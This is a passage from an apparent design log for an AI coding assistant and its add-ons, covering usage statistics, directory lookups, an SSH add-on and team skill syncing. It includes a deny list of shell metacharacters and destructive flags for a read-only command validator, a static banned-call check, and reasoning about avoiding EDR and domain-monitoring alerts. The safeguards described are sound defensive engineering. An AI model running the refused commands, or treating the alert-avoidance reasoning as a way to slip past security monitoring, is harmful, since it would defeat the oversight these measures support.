  `usage` is **user-scope only** (a repository could otherwise collect everybody's usage) and **shared**
  (section "Usage dashboard": the team must all point at one store).
- **One shard per person, day and install** (`usage/store.ts`): a whole day rewritten each push, so a
  push is idempotent and a half-finished one is repaired by the next; per install because several windows
  (or Fire Code chats) of one person each keep their own local queue and would overwrite each other's day.
  Folder `<root>/<user>/<day>__<instance>.jsonl`; S3 `<prefix>usage/...` (no deletes - `s3/remove.ts`
  stays the only destructive caller); vector stores one document per shard with a 2-d token vector, read
  back with `scan`. The local `usage-events.jsonl` is a queue, pruned 14 days after a push; a changed store
  resets the mark so the new store is refilled. A save writes a test shard before it is kept.
- **`computeDashboard` is pure** (`usage/dashboard.ts`), so every number is pinned from fixtures:
  totals vs the previous period of equal length, timeline (hour/day/week/month by span), weekday×hour heat
  map in the viewer's zone, ranked skills/tools with sparklines, rising skills, people, contributors
  (inventory authors plus `a` on events, so colleagues' work counts), your impact, unused, recent, problems.
  **"Unused" is judged on the whole team's events whatever the scope** - "unused by me" is not a reason to
  delete. **An identical copy in a bucket mirror is not a duplicate** (§12r); same name/different content,
  same content/different names and near-identical names are.
- **The tab is self-contained** (`settings/UsageTab.tsx`, the `stagedFiles` pattern): it posts and listens
  on the transport itself rather than threading a dashboard through App's props. Delete reuses
  `deleteSkillFile`/`deletePythonTool`, which already refuse anything outside the writable folder, and
  takes two clicks; shared and bucket copies are only opened. On the shared Node host `saveUsageSettings`
  is admin-only by the `save*` rule.
- **Not verified against a live shared folder, bucket or cluster** - against a temp folder, a fake S3 and a
  fake vector writer.

### Automatic, backfilled, and about people (0.157.0)

Three follow-ups the user asked for in the same conversation, each reversing something above:

- **Collection starts by itself** ("should not wait for user to enable it") wherever a store exists:
  OpenSearch first, then any vector store, then a writable team bucket (`usage/auto.ts`, the user's own
  order for the first two). `usage.store` still wins; `usage.enabled: false` is now an *opt-out*. A folder
  is never guessed. This is still not telemetry: the stores are ones the user configured for the team.
  `cachedUsageChoice` is recomputed on every `loadSettings`; the first push is scheduled 15s after a
  session first sees a store.
- **The initial statistics come from saved conversations** (`usage/backfill.ts`, `usage_store.rs`
  `backfill`), once per install (`usage-backfill.json`), tasks last saved before it ran, calls spread
  between a task's created and updated times; no failures (a transcript does not record them). Fire Code's
  helper does it in parallel, and reads/writes shared-folder shards (`usage` op: `write`, `writeProfile`,
  `read` with every unreadable file named); Node otherwise, same layout. **The helper never does S3 or
  vector stores** - network stays in the one HttpClient (invariant 2). The Rust test fixture and
  `automatic.test.ts`'s are the same task, so the two implementations cannot drift unseen.
- **Profiles** (`usage/profileTool.ts`): the host never calls a user-info tool itself - that would run an
  MCP or Python tool with no approval. The prompt asks the *agent* to call it once (named by
  `usage.userInfoTool`, else found by name: `whoami`, `user_info`, `employee_lookup`...), then
  `record_user_profile` (`edit`, preview shows the literal fields and destination; "never guess a field").
  Only while collecting and while nothing was recorded in 30 days, so the prompt section is absent on
  every other turn. Profiles are `_profiles/<user>.json` beside the shards; the dashboard shows names and
  a By-team table.

### The company directory first, and a leaderboard (0.158.0)

Asked for: the built-in Windows lookup as the *primary* source of who people are, a skill or Python tool
as the secondary, authors enriched in the background, Rust when Fire Code is there; and the leaderboard
changes offered earlier.

- **No PowerShell, ever, and only the signed-in user in the background** (0.161.0). The PowerShell
  fallback (`-EncodedCommand`, DirectorySearcher) raised a security alert on a managed machine; it is
  deleted, and `directory.test.ts` fails if `directory.ts` spawns anything. With no helper the directory is
  unused. After a push only this user is looked up; authors and colleagues only when the dashboard opens -
  batched lookups for everyone, unasked, read as enumeration to a domain's monitoring.
- **`usage/directory.ts` / `directory.rs`**: one search per twenty names,
  `(&(objectCategory=person)(objectClass=user)(|(sAMAccountName=)(userPrincipalName=)(mail=)(displayName=)))`,
  names RFC 4515-escaped (both implementations, same tests), PowerShell names on stdin and the script
  ASCII and fixed (a test pins that it has no write verbs). Not on a domain - this development machine -
  answers `available: false` with Windows' reason; **a real domain's answer has never been seen** and is
  simulated in `directory.test.ts` in the script's exact output shape.
- **Background** (`enrichFromDirectory`): after every push and when the dashboard opens (bounded to 8s),
  for this user, every author label and everyone in the events; cached in `usage-directory.json` (found
  30 days, not listed 7, unreachable 1). This user's entry becomes their profile in the store, which is
  what keeps the agent from being asked. Directory fields win; a tool-recorded profile fills gaps.
- **The agent prompt is now the fallback**: only after the directory has answered for this user
  (`directoryChecked`), and a skill named like a lookup (`who-am-i`, `user-info`) qualifies when no tool
  does - the agent reads and follows it with its own tools. A skill cannot authorise `http_request` to a
  host (only the user's own words can), which is why the directory and Python tools matter more.
- **Leaderboard**: `Contributor.added`/`updated` (labels dated in range: version 1 is new) and `impact`
  (uses × people reached); the panel ranks by written, impact or this period (`rankContributors`).
  Profiles are looked up exact then lower-case, because the directory is asked in lower case.

### Several sessions on one storage folder, without locks (0.159.0)

Asked: will several sessions race? Several VS Code windows share one storage folder, so in 0.156-0.158
they did - a shared queue file rewritten by clean-up while another window appended (lost events), a
time-based "pushed through" mark one window could move past another's event (lost), and the past-chat
import started twice (duplicated). Asked to fix it "in a robust way that will work for sure", so nothing
relies on a lock that a crashed window could leave held:

- **Each session appends only to its own files**: `usage/queue/<day>__<session>.jsonl`. No file has two
  writers. The import writes fixed names (`<day>__backfill.jsonl`), replaced not appended; 0.157's single
  file is moved to `<day>__legacy.jsonl` by deterministic names, safe if two windows do it together.
- **A day is pushed by its signature** (its files' names and sizes), recorded in `usage/pushed.json`,
  written whole and merged. A changed day is pushed again; a lost update to the record only re-pushes.
- **Every pusher checks its own write** (`pushUsage`): signature before reading, write, signature after.
  Unchanged: recorded. Changed: written again next round **whatever the record says** - the bug
  `concurrency.test.ts` found was a late, older write landing over a session that had already recorded the
  day, and the record alone left the older version in the store. Still changing after every round: recorded
  as *not* pushed. A session's first push re-writes the last two days, repairing a write a closed window
  never checked.
- **Clean-up deletes whole files** of days older than 14 days whose signature is the one pushed - never a
  rewrite. The import's cut-off is claimed with an atomic `wx` create, so every session computes the same
  events. Profile and directory-cache files are written whole (random temp names - the process id
  collided when one session wrote a day twice, the other bug the tests found); the directory cache is
  merged before writing.
- **`usage_stats`** (`usage/statsTool.ts`, asked for: "tools to access this statistics data, so that user can
  ask agent to provide more customized metrics"): summary / events / inventory / people. It and the
  dashboard read through one loader, `gatherUsage` in the bridge, so they cannot disagree. Events come back
  as JSON records, so a large answer carries the truncation note's `dataframe` `result` handle and custom
  metrics are SQL over rows nobody retyped. Advertised when collecting (not dispatch-only - a usage
  question does not look like a reason to search for a tool), offloaded with its own family when an
  index exists. Read group.
- **Monthly roll-up** (`usage/rollup.ts`, 0.160.0, approved by the user *including deletion*): this
  **reverses** "nothing automatic deletes from a shared store" for one case only - an install's own usage
  day shards, after a month shard holding them was written **and read back complete**. Months roll up three
  days after they end and only when the install's queue has nothing unsent for them; once a day per session.
  Readers skip an install's day shards for a month once its month shard exists (`selectShards`; Rust
  `usage_store.rs` the same), so the gap between write and delete, or a roll-up that stopped half-way,
  counts nothing twice. A late day of a rolled month replaces that day inside the month (`pushUsage`,
  `usage/rolled.json`). **Days are read before the month**: the test of two sessions rolling up at once
  caught the other order writing an empty month over a good one. `S3ShardStore.removeShard` is the second
  caller of `S3Client.remove`; vector stores use `deleteByPaths`. `rollup.test.ts` runs every promise on
  all three kinds of store.
- `concurrency.test.ts` runs three sessions against one folder at once, holds a write to land last, and
  forces endless races; it was run repeatedly to be sure it is not passing by luck.

## 12ah. Codebase instructions, add-ons, and the cost of a chat (0.167.0, host 0.140.0, Fire Code 0.35.0)

Asked for together: Fire Code "taking lot of ram / space", "creating more chat sessions also takes more
space", codebase-level instructions above the standing ones and editable in Fire Code, and add-on Node
apps that give both products more tools once installed.

- **The host bundle carried copies of itself** - the biggest single cost, found by measuring rather than
  guessing. `--export-pkg` writes `light-code-pkg-*.cjs` into `apps/host`; git ignores it and
  `sourcePack.mjs` did not, so each build packed the previous exported bundle (each with its own pack):
  32.8 MB gzipped, a 49.7 MB `cli.cjs`, and V8 holds a script's whole source. **Idle host: 237 MB before,
  103 MB after**, per Fire Code chat. The pack now skips that name and any file over 2 MB, and
  `sourcePack.test.ts` holds the raw pack under 20 MB. Node flags (`--max-semi-space-size`,
  `--optimize-for-size`) were measured at ~2 MB and **not** adopted.
- **What a codebase's chats share** (`HostServices.codebaseDir`, `--codebase-dir`, Fire Code passes
  `projects/<id>/codebase`): checkpoint objects, the created Python venv, index bookkeeping, codebase
  instructions. Each was per chat, so every chat added a copy of the codebase's snapshots and a venv.
  - **Checkpoints share objects, never the index or refs** (`ShadowGit`'s third argument): each chat keeps
    its own `shadow.git` (HEAD, index - what two chats committing at once would fight over) and git writes
    objects to the shared store through `GIT_OBJECT_DIRECTORY`; the chat's older objects stay readable via
    `GIT_ALTERNATE_OBJECT_DIRECTORIES`. **`gc.auto=0` on a shared store**: one chat's gc sees only its own
    refs and would prune another chat's checkpoints. `sharedObjects.test.ts` runs real git.
  - **Found while testing it:** `restoreFiles` deleted every listed file when the checkpoint commit could
    not be read (each looked new). It now refuses first. Pre-existing, and worth not reintroducing.
  - Index manifests are seeded once from the chat's own folder, so the upgrade does not re-embed.
- **Hidden idle chat pages are unloaded** (Fire Code shell, `unloadMinutes`, default 5, 0 = never). The
  agent keeps running - its session outlives the page (§14) - and only an **idle** page goes, because the
  page's state word drives badges and notifications. Reopening reloads with the spent link, which the host
  answers with a fresh one. Shell requests to a page (`ask:`) are queued until it says `ready`, and re-sent
  if the link is replaced within 15 s, since the spent-link page says ready and is then replaced.
  **That recovery never worked, and the fix is worth keeping (Fire Code 0.37.0, reported as tabs stuck on "That
  link has already been used" after a restart):** a fresh link differs from the spent one only after the `#`,
  and assigning such an address to a frame is a fragment navigation, not a load - so the page sat on its error.
  Three changes, each enough alone: the shell gives a fresh link a **new frame** (`replaceWith`) unless the page
  has posted `connected` and the origin is unchanged; the client keeps a session already in this tab's
  `sessionStorage` when its link is refused; and it reloads on a `hashchange` carrying `#t=`.
  `apps/sun/native/ui/shell.test.ts` is the first test of `shell.js` (jsdom, run as WebView2 runs it) and fails
  against the old assignment.
- WebView2's disk cache is capped at 32 MB (`with_additional_browser_args`, which **replaces** wry's
  default `--disable-features=...` - repeated first).
- **Codebase instructions** (`agent/codebaseInstructions.ts`): three levels, most specific first - the
  chat, codebase instructions, standing instructions (`always: true` skills). Rendered just before the
  skills, saying which wins; read every turn so a save reaches every chat's next message; cut at 20,000
  characters with the model told. **Outside the repository on purpose** (a repo able to write it could
  inject into every session): `<codebaseDir>/instructions/codebase-instructions.md`, else
  `<storageDir>/codebases/<slug>-<digest of the case-folded path>/`. Its own folder because the panel
  editor may open anything in the folder (`managedRoots`), and the codebase folder also holds the venv.
  Edited in Settings → Skills (`openCodebaseInstructions`) or Fire Code's dialog (Rust
  `Instructions`/`SaveInstructions`, `state::write_atomic`); `state.rs` pins the path against core's constant.
- **Add-ons** (`addons/discover.ts`): an npm package with `"lightCode": { "addon": { "main": … } }` whose
  main is an MCP stdio server. **MCP, not an in-process plugin API**: out of process (invariant 2 and the
  secret store stay ours, a crash dies alone), and the approval gate, Always/Ask/Never, timeouts, deny
  rules and the dispatcher all apply unchanged. Found in npm's global folder and `addons.folders`
  (user-scope only, `NEVER_SHARED`). **Installed is not enabled**: Enable writes an ordinary `mcpServers`
  entry tagged `addon: { package, version }`, so the MCP tab, JSON editor and export need nothing new.
  **Every change to the server set goes through `configureMcp` → `runnableServers`** (`wiring.test.ts`
  fails on a direct `mcp.configure`), which runs a tagged entry only at the enabled version, only while
  installed, **never when the workspace config names it** (a repo could otherwise switch on an installed
  add-on), and from where it is installed *here* with this host's runtime (`ELECTRON_RUN_AS_NODE` inside
  VS Code). The panel shows the program before the second press (invariant 8).
  `examples/light-code-addon-hello` is the copyable one; `endToEnd.test.ts` drives an add-on through the
  real registry and SDK to a tool call, and a test keeps the example discoverable.
- **Not verified in a running Fire Code window**: the instructions dialog and page unloading were checked by
  `node --check`, the Rust build and tests, and the Fire Code smoke test (which starts an agent with
  `--codebase-dir`), not by clicking through. The JetBrains plugin is bumped (0.4.32) and not built: no
  Gradle on this machine.

## 12ai. Add-on tabs, and the Linux add-on (0.169.0, host 0.143.0, Fire Code 0.38.0, add-on 0.1.0)

Asked for: an add-on that connects to Linux machines, runs simple read-only commands and downloads
files, with a tab (Linux icon) to add machines with labels - and, stated twice, **no tab in Light Code
or Fire Code unless the add-on is installed**, and **no security alerts** from the connections.

- **Add-on tabs are declared, never supplied** (`addons/page.ts`): `lightCode.addon.settings` gives a
  title, own fields, and a record list (noun, `keyField`, `summary` template, fields with `showWhen`,
  `actions` naming the add-on's own tools); `icon` an SVG inside the package (64 KB, shown only as an
  `<img>` data URI, which never runs script). No add-on HTML or script enters the panel: it holds secrets
  on screen and talks to the host. A broken page or icon is a `pageProblem`; the tools still work.
- **The tab exists only while installed**: `SettingsPanel` asks `requestAddons` and builds `addon:<pkg>`
  tabs from the answer, so uninstalling removes it, and an add-on without a page brings none.
- **Delivery** (`addons/delivery.ts`): values in `addons.settings[<pkg>]` (user-scope, inside the
  `NEVER_SHARED` `addons` block), secrets in secret storage as `addon:<pkg>:<record>:<field>`. At start
  `configureMcp` writes `<data>/settings.json` (no secrets - a test asserts the password is absent) and
  passes `LIGHT_CODE_ADDON_SETTINGS/DATA/DOWNLOADS` plus one `LC_SECRET_<hash>` per **stored** secret as a
  `${secret:...}` reference, resolved by the MCP client like any server's (§15 permits it: the user typed
  it into that add-on's own tab). An unstored secret is left out - an unresolvable reference would stop
  the server starting. Saving restarts a running add-on so changed secrets apply. `<data>` is
  `codebaseDir ?? storageDir` (per codebase in Fire Code, so a trusted host key is not re-trusted per chat).
  Each installed add-on's `downloads` is a read root.
- **Record buttons** call only an action the page declares (`<server>__<tool>`, `{ [keyField]: name }`),
  and only for an enabled add-on: user-initiated, so no approval, but never an arbitrary tool.
- **SSH runs in Node (`ssh2`), not plink or a Rust helper** - the user's question, answered: plink is on
  EDR watch lists (attackers carry it), and a new unsigned binary opening SSH is the shape that got the
  PowerShell directory lookup flagged. `ssh2` in the Node process already running Light Code adds no
  program and no child process. One pooled connection per machine (10 idle minutes), keep-alives, and
  **a refused sign-in is never retried** (no lockouts, no burst of failures in the remote auth log).
  Bundled to one CJS file with ssh2's two native speed-ups left out (both load inside `try`), so
  `npm i -g` fetches nothing else - `smoke.mjs` installs the packed tarball with plain npm and checks.
- **Read-only is enforced before sending** (`addons/linux/src/readonly.ts`), not left to approval
  ("Always" exists): no `; & > < $ ( ) backtick newline` outside single quotes, `|` between allow-listed
  programs by bare name, per-program flag refusals (`find -delete/-exec`, `sort -o`, `uniq a b`, `xxd a b`,
  `tail -f`, `journalctl --vacuum-*`, `dmesg -c`, `date -s`, `ss -K`, `systemctl` beyond status/show...).
  `sed`, `awk`, `perl`, `python`, `xargs`, `sudo`, `env cmd` are absent by design. The user may add
  programs on the tab. `readonly.test.ts` pins both what must pass and what must not.
- **Host keys: trust on first use, then refuse a change** (`known-hosts.json`), naming both
  fingerprints. `forget_host_key` is a tool (MCP cannot hide one from the model); its description says
  only on the user's word, and it asks for approval like the rest.
- **Never `agent: 'pageant'`**: ssh2 reaches Pageant that way by spawning its bundled `pagent.exe` - a new
  executable (the promise this add-on exists to keep) that the bundle does not even carry, so 0.2.0's Pageant
  could not work. 0.2.1 lists the named pipes for `pageant.<user>.*` (PuTTY 0.75+ listens there with the OpenSSH
  agent protocol) and passes that path; `pageant.test.ts` drives a stand-in Pageant on a real named pipe.
- Auth: Pageant (default; any key format), the Windows OpenSSH agent pipe, a key file (OpenSSH or
  `.ppk` v2 RSA - `ssh2` cannot read `.ppk` v3, which is detected and explained), or a password
  (also answers keyboard-interactive). Jump hosts via `forwardOut` from the bastion's pooled connection.
- Tested against a real SSH server (ssh2's server side, in-process): sign-in, first-use trust, changed
  key refused with nothing sent, password not retried, jump host, SFTP download, and the MCP tools.
  `installed.test.ts` copies only the published files and runs them through core's discovery, delivery
  and `McpRegistry`. **Not verified against a real Linux machine, Pageant or the Windows agent.**
- In Fire Code each codebase with its own settings file has its own machine list (settings live in the
  config); linking codebases to one settings file shares it.
- **Panel-only tools** (0.170.0, for "Set up SSH key"): an MCP tool with `_meta["lightCode/panelOnly"]`
  is kept out of the registry's tool list entirely (`McpRegistry.panelTools`), so neither the prompt nor
  `call_tool` reaches it; only a declared page action does, through `callPanelTool`, which returns the
  structured result. The add-on registers such a tool only when `LIGHT_CODE_ADDON_PANEL_TOOLS=1` (set by
  delivery) - an older Light Code would list it to the model. Actions gained `confirm` (second press,
  `{field}` filled) and `showWhen`. A result `{ lightCode: { recordUpdate } }` changes the record as if
  typed (`cleanAddonValues`: declared fields only, never a secret).
- **Set up SSH key** (`addons/linux/src/keySetup.ts`): one ed25519 key per PC at
  `~/.ssh/light-code_ed25519` (reused, never replaced, `wx`; unencrypted as `ssh-keygen` defaults, and
  `.ssh` is on the agent's never-read floor), installed by one fixed command whose only variable is the
  generated public line, checked against its exact shape before quoting; proven by a key-only sign-in
  before the record switches to `auth: key`. Tested against the in-process SSH server with real
  signature checks, and a server refusing keys leaves the password in place.
- Default add-on folders also read `prefix=` from the user's `.npmrc` (`NPM_CONFIG_USERCONFIG` honoured)
  and look beside `node.exe` (nvm-windows) - never beside VS Code's own executable.
- **Settings → Add-ons** (puzzle icon) holds the installed list, Enable, and the folders (with Browse);
  the MCP tab no longer lists add-on servers (their config entry carries `addon`), so it shows only what
  the user configured. **An add-on's own tab shows only while it is enabled** (the user's rule: disabled
  means no tab; settings are kept). The add-on tab lists its tools with Ask/Always/Never, saved through
  the same `setMcpToolPermission` the MCP tab uses, and re-reads itself on every `mcp` message.
- **Browse works in Fire Code now**, every Browse button: the Node host has no dialog, so the chat page
  sends `browseForPath` to the shell (`pick`), Rust opens an `rfd` dialog (`PickPath`, chat must exist,
  purpose bounded), and the answer comes back as `picked` and is redelivered to the app as `pathPicked`.
- **Enable never fails out of sight** (0.172.0, reported from real use: "starting MCP failed" in VS Code, nothing in Fire
  Code, no Linux tab - error text unknown). A throw while starting skipped `postAddons`, so no tab, and `reportFailure`
  sent the reason to the chat behind Settings. Now: once saved it is enabled and the list is always sent; add-on
  handlers use `reportAddonFailure` (Add-ons tab or the add-on's own tab); one add-on's delivery (secrets included) is
  inside its own try in `configureMcp`; the panel-open failure is kept as `mcpStartProblem` and shown on the Add-ons
  tab; a failed add-on has **Start again**. `apps/host/src/addonEnable.test.ts` drives Enable on a running host.
  **The office cause itself is still unknown** - the next report will carry the message.
- **`done` is posted before a turn finishes** (it still saves the chat): `userTurnWindingDown` and
  `userTurnSettled` let New chat with a handoff wait out that gap instead of refusing. `handoff.test.ts`
  failed only on a loaded machine, three times, before its assertion was made to print the reason.

## 12aj. Private skills, skill defaults, archived chats, AutoSys header value (0.173.0, host 0.146.0, Fire Code 0.41.0)

Asked for together, from real use.

- **Which skills go to the team** (`teamSkills.keepPrivate`, a new top-level user-scope key, `NEVER_SHARED`).
  `handlePublishTeamSkills` saves the ticks it was sent, sends the rest, and **takes back** a private
  skill's earlier copy - from this machine's own collection only, and only paths `listPaths` shows are
  there. Status gains `private` / `withdraw`. `host/teamSkillSelection.test.ts` pins it by reading `bridge.ts`.
- **Skill defaults** (`skillDefaults`, by skill then placeholder, user-scope only, `NEVER_SHARED`;
  `skills/defaults.ts`). The user's answers, never written into the skill (it may be shared). Told twice:
  a `## Skill defaults` prompt section beside the skills, and `ToolExecutionContext.annotateRead` appends
  them to `read_file`'s result for that skill's file - where the skill's "ask the user" sits. Detection
  (`{{name}}`, capitalised `<NAME>`) only *suggests* boxes; lower-case `<x>` and `${x}` are not taken
  (HTML, generics, shell). Defaults are answers, not permission (§6b).
- **Codebase instructions moved to the end of the prompt** (after the mode guidance, before only the
  plan) with a pointer at the top. Reported as "no impact"; the wiring was verified correct (same file in
  Rust and core, read every turn), so the cause taken is placement: mid-prompt, followed by the long tool
  and mode sections. **Not verified against the reporting user's model** - if it recurs, look at what
  model it is and the full prompt, not the wiring.
- **Fire Code chats are never renumbered** (`Project.last_chat`, plus `chat_numbers_on_disk` for chats
  closed before it existed). `NewChat` used `max(open)+1`, so closing the highest chat and opening a new
  one reused its folder - and its conversation (the host keeps the open task in the chat's data dir).
  `CloseChat { archive }`: archive moves it to `Project.archived` (folder kept); close deletes the
  folder in a background thread with retries (locks linger after the job is killed; a folder that will
  not go is harmless, its number is retired). **Absent `archive` means archive** - the choice that loses
  nothing. `NewChat { archived }` brings one back under its own number. `DeleteArchivedChat` deletes for good.
- **AutoSys sign-in header value** (`auth.basicHeaderValueRef` → secret `autosys:basicHeaderValue`):
  pasted whole (e.g. `Basic <base64>`), sent verbatim in `basicHeaderName` by `withHeader`; the
  username and password are then not required. Never prefixed by us - a prefix added to a correct value
  is a 401. **Not verified against the live gateway.**
- **Diagram Save SVG / Save PNG did nothing** in VS Code and Fire Code (0.174.0, Fire Code 0.42.0): an
  `<a download>` is ignored by a webview and by Fire Code's window. `diagrams/saveFile.ts` -
  `SaveFileContext`; where the host declares `savesFiles` the bytes go as `saveFile` (base64) and come
  back as `fileSaved`. VS Code: `HostUi.savesFiles` + its Save dialog (`handleSaveFile`). Fire Code: the
  page's client intercepts `saveFile` like `browseForPath`, Rust opens an `rfd` Save dialog and writes
  (`files.rs`, own base64 decoder - no new crate on the pinned toolchain). Plain browser: download.
- **Buttons show they are working** (`buttonFeedback.ts`, reported as "stone buttons"): a click whose
  handler posts to the host marks the button `data-lc-busy` (spinner, progress cursor) until the next
  non-streaming host message or 20 s. One mechanism, not a busy flag per component.
- **`fire-fs` is its own package in a Cargo workspace** (`apps/sun/native/fire-fs/Cargo.toml`, own
  version, source still at `src/bin/fire_fs.rs` and shared by `#[path]`). As a second binary of
  `fire-code` every version bump rebuilt it - Polars, thin LTO - measured at **8 min** for a bump that
  changed nothing in it. Bump `fire-fs`'s version only when the helper changes. `default-members` keeps
  plain `cargo build`/`cargo test` covering both; VS Code's slim helper is `-p fire-fs --no-default-features`.
  The helper keeps the window's manifest (UTF-8 code page) through its own `app.rc` naming the same files.

## 12ak. Read-only DevOps access, more AutoSys reading, and what a test saw (0.175.0, host 0.148.0, Fire Code 0.43.0)

- **`readOnly` on every DevOps connection** (`atlassianConnectionShape` and `confluence`; tick box under "Let the
  assistant use…"). `atlassian/readOnly.ts` `toolsForAccess` keeps only `group: 'read'` tools and appends a
  read-only sentence to each. **Left out, not described as unavailable**: a visible tool gets tried, and the user
  would approve a change the server then refuses. Every DevOps writer is `edit` or `command` - keep it so, the
  split depends on it. `httpTrace.test.ts` pins that all five registrations pass through it.
- **AutoSys reading**: status filters `machine`/`withinHours`/`runningLongerThanMinutes` (`runMatches`), find
  filters on the definition (`definitionMatches`), and `autosys_machines`, `autosys_schedule`, `autosys_calendar`,
  `autosys_global_variables`. Time and schedule rules are pure in `atlassian/autosysSchedule.ts` (autorep's
  `MM/DD/YYYY HH:MM:SS` read in local time; windows past midnight wrap; a calendar-only job is listed under its
  calendar, never expanded by guess). New address templates `machines`, `machine`, `globalVariables`,
  `calendar`, `extendedCalendar` - **guessed from the AEWS layout, not verified against a live server**; a 404
  names the `autosys.paths` key. No run history: AEWS reports the latest run only.
- **Test connection is recorded** (`platform/httpTrace.ts`, reported: Postman showed 403, the test said something
  else). `tracingHttpClient` wraps the one HttpClient (invariant 2 unchanged) for the test only - it reads bodies
  whole - and `atlassianConnection`/`autosysGatewayAuth`/the client factories take an optional `http`; a test gets
  a fresh, uncached gateway strategy so its token request is recorded too. **Everything is masked before it is
  kept**: authorization headers (scheme + length; Basic keeps the user name), cookies, secret-named headers, query
  params and body fields, plus the product's stored secrets by value. `atlassianTest.diagnostics` -> Details
  (open on failure, Copy). `describeAtlassianFailure` now names 401/403/404 and stops calling AutoSys and Jenkins
  credentials a "personal access token".
- **The AutoSys site address is used as typed** (0.176.0, reported: Test connection 404). The default templates began
  with `/AEWS`, so an address ending in `/AEWS` requested `/AEWS/AEWS/...`. Defaults now hold only the resource and query
  (`/job-run-info?filter=...`); the address carries the prefix, and the panel placeholder shows it. Do not put a prefix
  back into the defaults.

## 12al. Runs and who started them, tools that always ask, banned calls, a team repository (0.177.0, host 0.150.0, Fire Code 0.45.0)

Asked for together, from real use.

- **One approved-tools list per user** (the reported bug: approving in VS Code, asked again in Fire Code).
  Fire Code's list was in its own data folder and VS Code had none, so each kept its own approvals.
  `platform/node/sharedApprovals.ts` names `%LOCALAPPDATA%light-codeapprovalsapproved-tools.json`
  (XDG elsewhere); the extension, the Node host (not `--server`, and `--approved-tools` still wins) and
  Fire Code (`system::shared_approvals_file`) all use it. Fire Code merges its old list in once
  (`merge_approvals`: adds, never replaces). The folder is on the reach floor - a tool able to write it
  could approve itself. Still per machine and per user, as section 13 requires.
- **`autosys_runs`** (`atlassian/autosysRuns.ts`): runs of a list of jobs today or in the last N hours,
  from `paths.runHistory` and `paths.eventHistory`. A run is **manual** when a STARTJOB/FORCE_STARTJOB
  event for the job lands within 5 minutes before its start (who and when from the event), a **retry**
  when its try number is above 1, and **unknown** when no event history exists - never "scheduled" by
  default, since a guess there is exactly the answer somebody acts on. A missing endpoint (404) is named.
  **The user's server has no `job-run-info` at all** (404 in Postman; `v1/job/NAME` exists), so the
  defaults are templates to be pointed at their real endpoints - asked for, not yet known.
  `autosys.testJob`: Test connection reads that job, the same request as Postman's.
- **`__always_ask__ = True`** in a tool's source (`declaresAlwaysAsk`, module level only): the adapted
  tool carries `alwaysAsk`, the loop puts it on the approval request, `decideFromPolicy` returns
  "ask" before any grant, and the prompt hides "Always allow". In the source, so it is part of the
  approved bytes and travels to every colleague - a setting would be one person's.
- **`python.bannedCalls`**: checked in the worker with `ast` (aliases, `from x import y`, attribute
  chains) at load and before every call, kernel runs included; refused with the line. Delivered as
  `LIGHT_CODE_BANNED_CALLS`, set **last** in `childEnv` so `python.env` cannot replace it, and part of
  the worker fingerprint so a change restarts it. **A static check, said plainly**: `getattr` with a
  built string gets past it; source review is still the boundary.
- **Team repository** (`teamrepo/sync.ts`, config `teamRepo`, user-scope, shared under DevOps). The
  user's decisions: **commit directly** (no pull requests), **two-way**, **deletions stay in the repo**,
  a **branch** of their choice (created from the default branch), and Bitbucket's token - offered only
  when Bitbucket is configured. All REST (`browse` PUT multipart with `sourceCommitId`, `changes`,
  `raw`), so the one HttpClient and no git binary. The rules that keep it from making a mess:
  - **Never overwrite.** State records each file's last agreed commit and hash; a file changed on both
    sides, or a 409 because someone committed first, is a conflict, reported and left alone.
  - **Pull goes only to its own mirror** (`mirrorRoot/teamrepo/<project>-<repo>-<digest>`), read-only
    in the skill and tool search paths, and **push reads every other folder skills and tools load from** -
    the save folder, the project folder, every S3 bucket mirror - never the team mirror, so the two syncs
    cannot bounce a file. **0.177.0 pushed only the save folder and skipped bucket-synced files** ("each
    colleague pushes their own"); reported from real use as one skill synced and no tools, because a team
    keeping everything in a bucket has nearly nothing that is "only theirs". Reversed in 0.178.0: the bucket
    is the team's store and the repository holds the same. Identical bytes are agreement (including after a
    409 - two people pushing one bucket file); a name in two local folders pushes the first and lists a
    differing second. Dotfiles (`.registry.json`, `.lightcode-sync.json`) never travel.
  - **A conflict needs both sides changed from the last agreed version** (0.179.0, reported: a red list of
    "changed both here and in the repository"). The first rule compared only the repository with what was
    last pushed, so a colleague's edit arriving by repository before the bucket brought it here read as a
    clash. Unchanged here and newer there is `behind` - grey, cleared when the bucket catches up. Versions
    are compared by `contentHash` (BOM, CRLF and trailing whitespace ignored for text; bytes for binary),
    so a server or editor storing other line endings never reads as an edit. State is version 2; a
    version-1 record is carried over by re-hashing the team copy where it still matches.
  - **Switching the S3 bucket folders off** (0.180.0, asked for: "safely switch s3 bucket off when repository is
    added cleanly"). `handleRetireS3Buckets`: bucket sync, then repository sync, refuse on an error or any
    conflict, then `checkCoverage` - every file in every bucket mirror must be in the repository with the same
    content, or be an unchanged copy the repository has a newer version of. Check and the switch run the same
    path; the switch only acts after a clean pass, so a file arriving in between is caught. It **only unticks**
    `enabled` on the mirrors - nothing deleted, re-ticking undoes it - and `releaseFromRecord` drops those
    files from `pushed` so they are not reported as deleted here; they keep loading from the team copy.
    `wiring.test.ts` pins the order and that the handler deletes nothing. Released files go into
    `state.released`, not out of `pushed`: their base follows the repository while no copy is here, so an
    edit saved later into a local folder is an ordinary update, not a clash (0.181.0).
  - **New skills and tools are saved outside the project while the repository is on** (0.181.0, asked for:
    "ideally it should be in some other folder outside current working folder"): `teamRepoPlan().own` =
    `<mirror root>/teamrepo/<id>/saved-here/{skills,tools}`. Precedence: `skills.dir` / `python.toolsDir`,
    then a bucket folder marked Publish, then this, then the project folder. The project folder stays loaded
    and committed. The panel shows the path.
  - **Every skill and tool folder is a read root** (`skillSearchPath()`, `python.toolDirectories()` in the
    tool context). Found while doing the above: skills outside the project (bucket mirrors, the team copy)
    were outside every root, so VS Code asked to read each skill body and Fire Code refused them as inside
    its own data folder (`fs/reach.ts`). Read only; writes still go through write_skill and the Python tools.
- **"Only me" or "the team" when a skill or tool is created** (0.182.0, asked for: "an option to choose if he
  wants to keep a skill for himself when it is created"). `audience: 'me' | 'team'` on write_skill and
  create/update_python_tool; the description tells the model to **ask** (ask_user_form) for a new one rather
  than guess, and omitting it on an update keeps the file where it is. "me" writes to
  `HostServices.personalDir` (`personalLibraryDir()`: `%LOCALAPPDATA%\light-code\personal\{skills,tools}`,
  one per user for the extension, the Node host and Fire Code; **absent with --server**, where every user is
  the service account). Never uploaded (`onSaved` skipped), never in the team repository's push sources,
  and counted as private for the team skills pool (`isPersonalSkill`). Loaded in every project, right after
  the save folder so the user's own win a name. The approval prompt's `note` states the destination
  (`sharedWith()`: bucket folder marked Publish, team repository, or "this project only"), so the choice
